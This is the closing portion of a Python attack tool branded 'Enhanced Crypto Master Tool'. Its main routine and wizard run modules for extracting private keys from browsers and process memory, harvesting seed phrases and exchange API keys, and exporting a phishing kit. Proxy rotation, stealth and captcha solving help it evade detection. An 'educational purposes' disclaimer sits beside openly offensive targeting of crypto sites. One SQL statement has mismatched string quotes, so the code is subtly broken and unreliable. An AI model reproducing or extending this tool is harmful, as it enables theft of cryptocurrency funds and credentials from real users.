            html += f"<tr><td>{finding.get('match_value', 'N/A')}</td><td>{finding.get('type', 'N/A')}</td><td>{finding.get('severity', 'LOW')}</td><td>{finding.get('description', 'N/A')}</td></tr>"
        html += """
</table>
</body>
</html>
"""
        with open(html_report_filename, 'w', encoding='utf-8') as f:
            f.write(html)

    def _print_summary(self, stats):
        """Print scan summary"""
        print("\n" + "=" * 80)
        print("                    ENHANCED CRYPTO MASTER SCAN SUMMARY")
        print("=" * 80)
        print(f"[*] Total Findings: {stats['total_findings']}")
        print(f"[*] Unique Sites with Findings: {stats['sites_scanned']}")
        
        # This section is now redundant with _print_enhanced_summary, keeping for diff clarity
        # print(f"\n[*] Finding Types:")
        # for finding_type, count in sorted(stats['finding_types'].items()):
        #     print(f"    {finding_type}: {count}")
        
        # print(f"\n[*] Severity Breakdown:")
        # for severity, count in stats['severity_counts'].items():
        #     if count > 0:
        #         print(f"    {severity}: {count}")
                
    def _print_enhanced_summary(self, stats):
        """Print enhanced scan summary with all modules"""
        print("\n" + "=" * 80)
        print("                    ENHANCED CRYPTO MASTER SCAN SUMMARY")
        print("=" * 80)
        print(f"[*] Total Findings: {stats['total_findings']}")
        
        # Print findings by module
        print("\n[*] Findings by Module:")
        print(f"    Crypto Scanning: {stats['crypto_findings']}")
        print(f"    XSS Vulnerabilities: {stats['xss_findings']}")
        print(f"    CSRF Vulnerabilities: {stats['csrf_findings']}")
        print(f"    Seed Phrases Extracted: {stats['seed_phrase_findings']}")
        print(f"    Memory Keys Extracted: {stats['memory_extraction_findings']}")
        
        # Print crypto finding types if any
        if stats['crypto_findings'] > 0 and stats['crypto_finding_types']:
            print("\n[*] Crypto Finding Types:")
            for finding_type, count in sorted(stats['crypto_finding_types'].items()):
                print(f"    {finding_type}: {count}")
        
        # Print severity distribution
        print("\n[*] Severity Breakdown:")
        for severity, count in stats['severity_counts'].items():
            if count > 0:
                print(f"    {severity}: {count}")
        
        # Print sites scanned
        print(f"\n[*] Unique Sites with Findings: {stats['sites_scanned']}")
        
        # Print disclaimer
        print("\n" + "=" * 80)
        print("DISCLAIMER: This tool is for educational and research purposes only.")
        print("=" * 80)

    async def close(self):
        """Close session"""
        if self.session:
            await self.session.close()

    def _save_finding_to_db(self, finding: Dict):
        """Save a generic finding to the centralized findings table."""
        if not self.current_scan_session_id:
            print("[!] No active scan session to save finding to. Skipping.")
            return

        # Ensure all required fields are present or defaulted
        finding_data = {
            'scan_session_id': self.current_scan_session_id,
            'timestamp': finding.get('timestamp', datetime.now().isoformat()),
            'type': finding.get('type', 'unknown_finding'),
            'severity': finding.get('severity', 'INFO'),
            'url': finding.get('url', 'N/A'),
            'category': finding.get('category', 'general'),
            'match_value': finding.get('match_value', ''),
            'description': finding.get('description', 'No description provided.'),
            'context_snippet': finding.get('context_snippet', ''),
            'raw_details': json.dumps(finding.get('raw_details', {}))
        }

        with sqlite3.connect(self.db_path) as conn:
            cursor = conn.cursor()
            cursor.execute("""
                INSERT INTO findings (scan_session_id, timestamp, type, severity, url, category, match_value, description, context_snippet, raw_details)
                VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
            ''', (
                finding_data['scan_session_id'],
                finding_data['timestamp'],
                finding_data['type'],
                finding_data['severity'],
                finding_data['url'],
                finding_data['category'],
                finding_data['match_value'],
                finding_data['description'],
                finding_data['context_snippet'],
                finding_data['raw_details']
            )
            conn.commit()

    def _save_finding(self, finding):
        """Save a single crypto finding to the centralized findings table."""
        # Map old crypto finding structure to new generic finding structure
        generic_finding = {
            'type': f"crypto_{finding.get('type', 'unknown')}",
            'severity': finding.get('severity', 'MEDIUM'),
            'url': finding.get('url', 'N/A'),
            'category': finding.get('category', 'crypto_asset'),
            'match_value': finding.get('match', ''),
            'description': finding.get('description', ''),
            'context_snippet': finding.get('snippet', ''),
            'raw_details': finding.get('details', {}) # Old 'details' becomes new 'raw_details'
        }
        self._save_finding_to_db(generic_finding)

async def run_wizard():
    """Run the tool in interactive wizard mode."""
    print("\n" + "="*80)
    print("ENHANCED CRYPTO MASTER TOOL - INTERACTIVE WIZARD")
    print("="*80)

    # Ask for operation mode
    print("\n[+] Choose an operation mode:")
    modes = ["scan", "xss", "csrf", "seed-phrase", "memory-extraction", "analyze-address", "analyze-contract", "all"]
    for i, mode in enumerate(modes, 1):
        print(f"  {i}. {mode}")
    mode_choice = input("Enter your choice (1-8): ")
    try:
        mode = modes[int(mode_choice) - 1]
    except (ValueError, IndexError):
        print("[!] Invalid choice. Defaulting to 'scan'.")
        mode = "scan"

    # Ask for target URL or address
    if mode == "analyze-address":
        target = input("\n[+] Enter the cryptocurrency address to analyze: ")
    elif mode == "analyze-contract":
        target = input("\n[+] Enter the smart contract address to analyze: ")
    else:
        target = input("\n[+] Enter the target URL: ")

    # Ask for stealth mode
    stealth_mode = input("\n[+] Enable stealth mode? (y/n): ").lower() == 'y'

    # Ask for proxies
    use_proxies = input("\n[+] Do you want to use proxies? (y/n): ").lower() == 'y'
    proxy_list = []
    if use_proxies:
        proxy_file = input("  [+] Enter the path to your proxy file (optional): ")
        if proxy_file and os.path.exists(proxy_file):
            with open(proxy_file, 'r') as f:
                proxy_list = [line.strip() for line in f if line.strip()]

    # Ask for captcha API key
    captcha_api_key = input("\n[+] Enter your 2captcha API key (optional): ")

    # Ask to disable webrtc
    disable_webrtc = input("\n[+] Disable WebRTC to prevent IP leaks? (y/n): ").lower() == 'y'

    # Initialize the tool
    crypto_tool = EnhancedCryptoMasterTool(
        stealth_mode=stealth_mode,
        proxy_list=proxy_list,
        auto_browser=True,
        browser_popup=True,
        captcha_api_key=captcha_api_key,
        auto_proxy=use_proxies,
        disable_webrtc=disable_webrtc
    )

    # Run the tool
    if mode == "scan" or mode == "all":
        await crypto_tool.scan_all_crypto_sites()
    if mode == "xss" or mode == "all":
        await crypto_tool.test_xss_vulnerabilities(target)
    if mode == "csrf" or mode == "all":
        await crypto_tool.test_csrf_vulnerabilities(target)
    if mode == "seed-phrase" or mode == "all":
        await crypto_tool.extract_seed_phrases(target)
    if mode == "memory-extraction" or mode == "all":
        await crypto_tool.extract_keys_from_memory()
    if mode == "analyze-address":
        await crypto_tool.analyze_address(target)
    if mode == "analyze-contract":
        await crypto_tool.analyze_smart_contract(target)

    # Generate report
    crypto_tool.generate_report()

async def main():
    parser = argparse.ArgumentParser(description="Enhanced Crypto Master Tool - Ultimate Cryptocurrency Targeting & Security Suite")
    
    # Main operation mode
    mode_group = parser.add_argument_group('Operation Mode')
    mode_group.add_argument("--mode", choices=["scan", "xss", "csrf", "seed-phrase", "memory-extraction", "all"], 
                           default="scan", help="Tool operation mode (default: scan)")
    
    # Scanning options
    scan_group = parser.add_argument_group('Scanning Options')
    # Define crypto categories without instantiating the class
    crypto_categories = ["exchanges", "wallets", "defi", "nft", "mining", "trading", "all"]
    scan_group.add_argument("--category", choices=crypto_categories, 
                       default="all", help="Crypto category to scan")
    scan_group.add_argument("--max-sites", type=int, default=5, help="Max sites per category (default: 5)")
    scan_group.add_argument("--depth", type=int, default=1, help="Crawling depth for each site (default: 1)")
    scan_group.add_argument("--quick-scan", action="store_true", help="Run a fast high-priority scan (fewer sites, no Playwright)")
    
    # Target options
    target_group = parser.add_argument_group('Target Options')
    target_group.add_argument("--target-url", help="Specific URL to target")
    target_group.add_argument("--target-process", help="Specific process to target for memory extraction")
    target_group.add_argument("--analyze-address", help="Analyze a specific cryptocurrency address")
    target_group.add_argument("--analyze-contract", help="Analyze a specific smart contract address")
    
    # Security options
    security_group = parser.add_argument_group('Security Options')
    security_group.add_argument("--stealth", action="store_true", default=True, help="Enable stealth mode")
    security_group.add_argument("--no-stealth", dest="stealth", action="store_false", help="Disable stealth mode")
    security_group.add_argument("--proxy-file", help="File containing proxy list")
    security_group.add_argument("--auto-proxy", action="store_true", default=True, help="Automatically use and rotate built-in proxies")
    security_group.add_argument("--no-auto-proxy", dest="auto_proxy", action="store_false", help="Disable automatic proxy rotation")
    security_group.add_argument("--skip-proxy-test", action="store_true", help="Skip proxy testing to avoid hanging")
    
    # Browser options
    browser_group = parser.add_argument_group('Browser Options')
    browser_group.add_argument("--auto-browser", action="store_true", default=True, help="Automatically launch browser popup for better results")
    browser_group.add_argument("--no-auto-browser", dest="auto_browser", action="store_false", help="Disable automatic browser popup")
    browser_group.add_argument("--browser-popup", action="store_true", default=True, help="Enable browser popup for Instagram, Facebook, crypto sites")
    browser_group.add_argument("--no-browser-popup", dest="browser_popup", action="store_false", help="Disable browser popup")
    browser_group.add_argument("--disable-webrtc", action="store_true", default=True, help="Disable WebRTC to prevent IP leaks")
    
    # Anti-bot evasion options
    antibot_group = parser.add_argument_group('Anti-Bot Evasion Options')
    antibot_group.add_argument("--captcha-api-key", help="API key for 2captcha or similar service")
    antibot_group.add_argument("--captcha-solver", choices=["ai", "2captcha", "tesseract"], default="ai", help="Captcha solver to use")
    antibot_group.add_argument("--user-agent-type", choices=list(UserAgentManager.COMMON_USER_AGENTS.keys()) + ["random"], default="random", help="User agent type to use")
    
    # Parsing options
    parsing_group = parser.add_argument_group('Parsing Options')
    parsing_group.add_argument("--use-lxml", action="store_true", default=True, help="Use lxml for faster parsing")
    parsing_group.add_argument("--no-lxml", dest="use_lxml", action="store_false", help="Disable lxml and use BeautifulSoup only")
    
    # Output options
    output_group = parser.add_argument_group('Output Options')
    output_group.add_argument("--output-file", help="Custom output file name")
    output_group.add_argument("--verbose", action="store_true", help="Enable verbose output")
    output_group.add_argument("--validate-data", action="store_true", default=True, help="Validate data with Pydantic models")
    output_group.add_argument("--no-validate-data", dest="validate_data", action="store_false", help="Disable data validation")
    output_group.add_argument("--health-check", action="store_true", help="Run a health check of the tool and its dependencies")
    output_group.add_argument("--wizard", action="store_true", help="Run the tool in interactive wizard mode")
    output_group.add_argument("--export-csv", action="store_true", help="Export the report to a CSV file")
    
    # Parse arguments - argparse will handle help automatically
    try:
        args = parser.parse_args()
    except SystemExit:
        # argparse handles help and exits with SystemExit
        return

    # If the script was started without arguments, do a quick health check instead of a full scan
    # This avoids long-running scans on accidental runs and prevents the tool from appearing to hang.
    if len(sys.argv) <= 1:
        print("[*] No command-line arguments provided. Performing a quick health check instead of a full scan.")
        args.health_check = True
    # if len(sys.argv) <= 1:
    #     print("[*] No command-line arguments provided. Performing a quick health check instead of a full scan.")
    #     args.health_check = True

    if args.wizard:
        await run_wizard()
        return
    
    # Load proxy list if provided
    proxy_list = []
    if args.proxy_file and os.path.exists(args.proxy_file):
        with open(args.proxy_file, 'r') as f:
            proxy_list = [line.strip() for line in f if line.strip()]
    
    # Initialize the tool with anti-bot evasion features
    try:
        print("[*] Initializing Enhanced Crypto Master Tool...")
        # Initialization messages are now inside the class constructor using logger
        crypto_tool = EnhancedCryptoMasterTool(
            stealth_mode=args.stealth, 
            proxy_list=proxy_list,
            auto_browser=args.auto_browser, 
            browser_popup=args.browser_popup,
            captcha_api_key=args.captcha_api_key,
            captcha_solver_type=args.captcha_solver,
            auto_proxy=args.auto_proxy,
            disable_webrtc=args.disable_webrtc,
            export_csv=args.export_csv,
            skip_proxy_test=args.skip_proxy_test
        )
        print(f"[+] EnhancedCryptoMasterTool initialized synchronously.")
    except Exception as e:
        print(f"\n\n🚨 CRITICAL ERROR DURING TOOL INITIALIZATION!")
        print(f"ERROR: {e}")
        import traceback
        traceback.print_exc()
        return
    
    try:
        await crypto_tool.setup() # Run async setup
        print(f"\n✅ EnhancedCryptoMasterTool setup complete! (stealth={crypto_tool.stealth_mode}, proxies={len(crypto_tool.proxy_list)}, auto_browser={crypto_tool.auto_browser})")
        crypto_tool.logger.info(f"Setup complete! (stealth={crypto_tool.stealth_mode}, proxies={len(crypto_tool.proxy_list)}, auto_browser={crypto_tool.auto_browser})")
    except Exception as e:
        print(f"\n[!] Warning during async setup: {e}")
        print("[*] Continuing with limited functionality...")
        crypto_tool.logger.warning(f"Async setup warning: {e}")
        crypto_tool.logger.info("Continuing with limited functionality...")

    # Apply quick-scan overrides to reduce startup time and maximize useful output
    if getattr(args, 'quick_scan', False):
        print("[*] Quick-scan enabled: limiting to 2 sites per category, depth=0, no Playwright")
        crypto_tool.logger.info("Quick-scan enabled: limiting to 2 sites per category, depth=0, no Playwright")
        args.max_sites = min(args.max_sites, 2)
        args.depth = min(args.depth, 0)
        # Reduce categories to high-value ones only
        args._quick_categories = ['exchanges', 'wallets']
        # Disable browser popup/Playwright heavy interactions
        crypto_tool.browser_popup = False
        crypto_tool.auto_browser = False
    else:
        print(f"[*] Normal scan mode: {args.max_sites} sites per category, depth={args.depth}")
        crypto_tool.logger.info(f"Normal scan mode: {args.max_sites} sites per category, depth={args.depth}")

    if args.health_check:
        await crypto_tool.health_check()
        return
    
    # Configure additional options
    crypto_tool.use_lxml = args.use_lxml
    
    try:
        # Initialize the database and perform maintenance
        print("[*] Performing database maintenance...")
        crypto_tool.logger.info("Performing database maintenance...")
        crypto_tool.perform_database_maintenance()
        
        # Validate target URL if needed
        if args.mode in ["xss", "csrf", "seed-phrase"] and not args.target_url:
            print(f"[!] Error: --target-url is required for {args.mode} mode")
            crypto_tool.logger.error(f"--target-url is required for {args.mode} mode")
            return
        
        # Execute based on mode - WITH ACTUAL TIME LIMITS
        if args.mode == "scan" or args.mode == "all":
            print("\n" + "="*70)
            print("ENHANCED CRYPTO MASTER TOOL - SCANNING MODE")
            print("="*70)
            
            # REAL-WORLD EXTRACTION: Run all real extraction methods
            print("\n[*] Running REAL-WORLD extraction methods...")
            crypto_tool.logger.info("Running REAL-WORLD extraction methods...")
            
            # 1. Extract real private keys from browser
            try:
                await asyncio.wait_for(crypto_tool.extract_real_private_keys(), timeout=60.0)
            except asyncio.TimeoutError:
                print("[!] Private key extraction timed out")
                crypto_tool.logger.warning("Private key extraction timed out.")
            except Exception as e:
                print(f"[!] Error extracting private keys: {e}")
                crypto_tool.logger.error(f"Error extracting private keys: {e}")
            
            # 2. Scan live blockchain wallets
            try:
                await asyncio.wait_for(crypto_tool.scan_live_wallets(), timeout=30.0)
            except asyncio.TimeoutError:
                print("[!] Live wallet scanning timed out")
                crypto_tool.logger.warning("Live wallet scanning timed out.")
            except Exception as e:
                print(f"[!] Error scanning live wallets: {e}")
                crypto_tool.logger.error(f"Error scanning live wallets: {e}")
            
            # 3. Extract exchange API keys
            try:
                await asyncio.wait_for(crypto_tool.extract_exchange_api_keys(), timeout=60.0)
            except asyncio.TimeoutError:
                print("[!] API key extraction timed out")
                crypto_tool.logger.warning("API key extraction timed out.")
            except Exception as e:
                print(f"[!] Error extracting API keys: {e}")
                crypto_tool.logger.error(f"Error extracting API keys: {e}")
            
            # 4. Export phishing kit if findings exist
            try:
                crypto_tool.export_phishing_kit()
            except Exception as e:
                print(f"[!] Error exporting phishing kit: {e}")
                crypto_tool.logger.error(f"Error exporting phishing kit: {e}")
            
        if args.target_url:
            print(f"[*] Targeting specific URL: {args.target_url}")
            crypto_tool.logger.info(f"Targeting specific URL: {args.target_url}")
            try:
                await asyncio.wait_for(crypto_tool._scrape_site(args.target_url, "custom", max_depth=args.depth), timeout=30.0)
            except asyncio.TimeoutError:
                print("[!] Scraping timed out after 30 seconds")
                crypto_tool.logger.warning("Scraping timed out after 30 seconds.")
            except Exception as e:
                print(f"[!] Scraping error: {e}")
                crypto_tool.logger.error(f"Scraping error: {e}")
        elif args.analyze_address:
            try:
                await asyncio.wait_for(crypto_tool.analyze_address(args.analyze_address), timeout=10.0)
            except asyncio.TimeoutError:
                print("[!] Analysis timed out")
                crypto_tool.logger.warning("Address analysis timed out.")
        elif args.analyze_contract:
            try:
                await asyncio.wait_for(crypto_tool.analyze_smart_contract(args.analyze_contract), timeout=10.0)
            except asyncio.TimeoutError:
                print("[!] Contract analysis timed out")
                crypto_tool.logger.warning("Contract analysis timed out.")
        elif args.category == "all":
            # Scan all categories with user-specified limits
            print(f"[*] Scanning all categories with {args.max_sites} sites per category, depth={args.depth}")
            crypto_tool.logger.info(f"Scanning all categories with {args.max_sites} sites per category, depth={args.depth}")
            for category in crypto_tool.crypto_targets.keys():
                try:
                    print(f"[*] Scanning category: {category}")
                    crypto_tool.logger.info(f"Scanning category: {category}")
                    await asyncio.wait_for(
                        crypto_tool.scan_crypto_category(category, args.max_sites, depth=args.depth),
                        timeout=30.0
                    )
                except asyncio.TimeoutError:
                    print(f"[!] Category {category} timed out, moving to next")
                    crypto_tool.logger.warning(f"Category {category} timed out, moving to next.")
                except Exception as e:
                    print(f"[!] Error in {category}: {e}")
                    crypto_tool.logger.error(f"Error in {category}: {e}")
        else:
            try:
                await asyncio.wait_for(crypto_tool.scan_crypto_category(args.category, args.max_sites, depth=args.depth), timeout=30.0)
            except asyncio.TimeoutError:
                print("[!] Category scan timed out after 30 seconds")
                crypto_tool.logger.warning("Category scan timed out after 30 seconds.")
        
        if args.mode == "xss" or args.mode == "all":
            print("\n" + "="*70)
            print("ENHANCED CRYPTO MASTER TOOL - XSS VULNERABILITY SCANNING")
            print("="*70)
            
            xss_findings = await crypto_tool.test_xss_vulnerabilities(args.target_url)
            print(f"[*] XSS scan completed. Found {len(xss_findings)} vulnerabilities.")
            crypto_tool.logger.info(f"XSS scan completed. Found {len(xss_findings)} vulnerabilities.")
        
        if args.mode == "csrf" or args.mode == "all":
            print("\n" + "="*70)
            print("ENHANCED CRYPTO MASTER TOOL - CSRF VULNERABILITY SCANNING")
            print("="*70)
            
            csrf_findings = await crypto_tool.test_csrf_vulnerabilities(args.target_url)
            print(f"[*] CSRF scan completed. Found {len(csrf_findings)} vulnerabilities.")
            crypto_tool.logger.info(f"CSRF scan completed. Found {len(csrf_findings)} vulnerabilities.")
        
        if args.mode == "seed-phrase" or args.mode == "all":
            print("\n" + "="*70)
            print("ENHANCED CRYPTO MASTER TOOL - SEED PHRASE EXTRACTION")
            print("="*70)
            
            seed_findings = await crypto_tool.extract_seed_phrases(args.target_url)
            print(f"[*] Seed phrase extraction completed. Found {len(seed_findings)} seed phrases.")
            crypto_tool.logger.info(f"Seed phrase extraction completed. Found {len(seed_findings)} seed phrases.")
        
        if args.mode == "memory-extraction" or args.mode == "all":
            print("\n" + "="*70)
            print("ENHANCED CRYPTO MASTER TOOL - MEMORY KEY EXTRACTION")
            print("="*70)
            
            try:
                memory_findings = await asyncio.wait_for(crypto_tool.extract_keys_from_memory(), timeout=60.0)
                print(f"[*] Memory extraction completed. Found {len(memory_findings)} keys.")
                crypto_tool.logger.info(f"Memory extraction completed. Found {len(memory_findings)} keys.")
            except asyncio.TimeoutError:
                print("[!] Memory extraction timed out after 60 seconds")
                crypto_tool.logger.warning("Memory extraction timed out after 60 seconds.")
        
        # Generate comprehensive report
        print("\n" + "="*70)
        print("ENHANCED CRYPTO MASTER TOOL - GENERATING REPORT")
        print("="*70)
        
        crypto_tool.generate_report()
        
    except KeyboardInterrupt:
        print("\n[*] Operation interrupted by user. Generating report from existing findings...")
        crypto_tool.logger.warning("Operation interrupted by user. Generating report from existing findings...")
        crypto_tool.generate_report()
    except Exception as e:
        print(f"[X] An unexpected error occurred: {e}")
        crypto_tool.logger.critical(f"An unexpected error occurred: {e}")
        import traceback
        traceback.print_exc()
    finally:
        await crypto_tool.close()

if __name__ == "__main__":
    asyncio.run(main())
